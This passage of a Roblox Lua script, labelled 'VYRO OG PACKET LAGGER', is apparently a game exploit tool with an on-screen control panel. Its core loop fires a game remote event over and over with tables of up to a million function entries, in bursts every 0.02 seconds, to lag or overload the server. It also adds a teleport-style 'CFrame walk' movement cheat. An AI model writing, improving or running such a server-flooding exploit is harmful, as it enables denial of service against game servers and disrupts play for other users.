-- ============ START BUTTON ============
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 12, 0, 222)
startBtn.Size = UDim2.new(1, -24, 0, 44)
startBtn.BackgroundColor3 = C.startBtn
startBtn.BorderSizePixel = 0
startBtn.Text = "START"
startBtn.TextColor3 = C.white
startBtn.TextSize = 16
startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 6
startBtn.Parent = main
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 12)
table.insert(contentParts, startBtn)

-- ============ POWER STEP LOGIC ============
local function setPower(v)
    v = tonumber(v)
    if not v then v = config.Intensity end
    config.Intensity = math.clamp(math.floor(v), 1, 1000000)
    pwVal.Text = tostring(config.Intensity)
end
pwMinus.MouseButton1Click:Connect(function() setPower(config.Intensity - 1000) saveConfig() end)
pwPlus.MouseButton1Click:Connect(function()  setPower(config.Intensity + 1000) saveConfig() end)

-- ============ PACKET EVENT FETCHING ============
local Event
do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        local kids = net:GetChildren()
        Event = kids[6]
    end
end

-- ============ STATE ============
local active = false
local lagThread = nil
local cframeConn = nil
local lastWalkTime = 0

-- ============ CFRAME WALK LOGIC ============
local function startCFrameWalk()
    if cframeConn then return end
    cframeConn = RunService.RenderStepped:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hum or not hrp then return end
        local mv = hum.MoveDirection
        if mv.Magnitude > 0 then
            local now = tick()
            if now - lastWalkTime >= config.CFrameDelay then
                lastWalkTime = now
                hrp.CFrame = hrp.CFrame + (mv * config.CFrameStuds)
            end
        end
    end)
end
local function stopCFrameWalk()
    if cframeConn then cframeConn:Disconnect(); cframeConn = nil end
end
local function paintWalk()
    if config.CFrameEnabled then
        walkToggle.Text = "WALK ON"
        walkToggle.BackgroundColor3 = C.accent
        walkToggle.TextColor3 = C.white
        walkStroke.Transparency = 0.1
    else
        walkToggle.Text = "WALK"
        walkToggle.BackgroundColor3 = C.input
        walkToggle.TextColor3 = C.gray
        walkStroke.Transparency = 0.5
    end
end
local function applyWalkState()
    paintWalk()
    if config.CFrameEnabled and active then startCFrameWalk() else stopCFrameWalk() end
end
walkToggle.MouseButton1Click:Connect(function()
    config.CFrameEnabled = not config.CFrameEnabled
    applyWalkState(); saveConfig()
end)

-- ============ PACKET LAG LOGIC (burst 3 · delay 0.02) ============
local BURST = 3
local DELAY = 0.02

local function paintRunning()
    TweenService:Create(startBtn, TweenInfo.new(0.15), {BackgroundColor3 = C.green}):Play()
    startBtn.Text = "STOP"
    statusPill.Text = "ACTIVE"
    statusPill.TextColor3 = C.green
end
local function paintIdle()
    TweenService:Create(startBtn, TweenInfo.new(0.15), {BackgroundColor3 = C.startBtn}):Play()
    startBtn.Text = "START"
    statusPill.Text = "IDLE"
    statusPill.TextColor3 = C.gray
end

local function startLagging()
    if active then return end
    if not Event then return end
    setPower(config.Intensity)
    active = true
    paintRunning()
    lagThread = task.spawn(function()
        local lastInt = config.Intensity
        local payload = table.create(lastInt, function() end)
        while active do
            if config.Intensity ~= lastInt then
                lastInt = config.Intensity
                payload = table.create(lastInt, function() end)
            end
            for _ = 1, BURST do
                pcall(function() Event:FireServer(payload) end)
            end
            task.wait(DELAY)
        end
    end)
    applyWalkState()
end
local function stopLagging()
    if not active then return end
    active = false
    paintIdle()
    if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
    applyWalkState()
end

startBtn.MouseButton1Click:Connect(function()
    if active then stopLagging() else startLagging() end
end)
UserInputService.InputBegan:Connect(function(input, gp)
    if listening then return end
    if not gp and input.UserInputType == Enum.UserInputType.Keyboard
        and input.KeyCode.Name == config.Keybind then
        if active then stopLagging() else startLagging() end
    end
end)

-- ============ MINIMIZE TOGGLE ============
local minimized = false
minimizeBtn.MouseButton1Click:Connect(function()
    minimized = not minimized
    if minimized then bgPicker.Visible = false end
    for _, part in ipairs(contentParts) do
        part.Visible = not minimized
    end
    TweenService:Create(main, TweenInfo.new(0.25), {Size = UDim2.fromOffset(240, minimized and MIN_H or FULL_H)}):Play()
    minimizeBtn.Text = minimized and "+" or "-"
end)

-- ============ DRAG ============
local dragging, dragStart, startPos = false
main.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = main.Position
    end
end)
UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement
        or input.UserInputType == Enum.UserInputType.Touch then
        local delta = input.Position - dragStart
        main.Position = UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y
        )
    end
end)
UserInputService.InputEnded:Connect(function(input)
    if dragging and (input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch) then
        dragging = false
        config.MainX = main.Position.X.Offset
        config.MainY = main.Position.Y.Offset
        saveConfig()
    end
end)

-- ============ INIT ============
paintWalk()
paintIdle()

print("[VYRO OG PACKET LAGGER] Loaded - burst 3 · delay 0.02 - press START or your keybind.")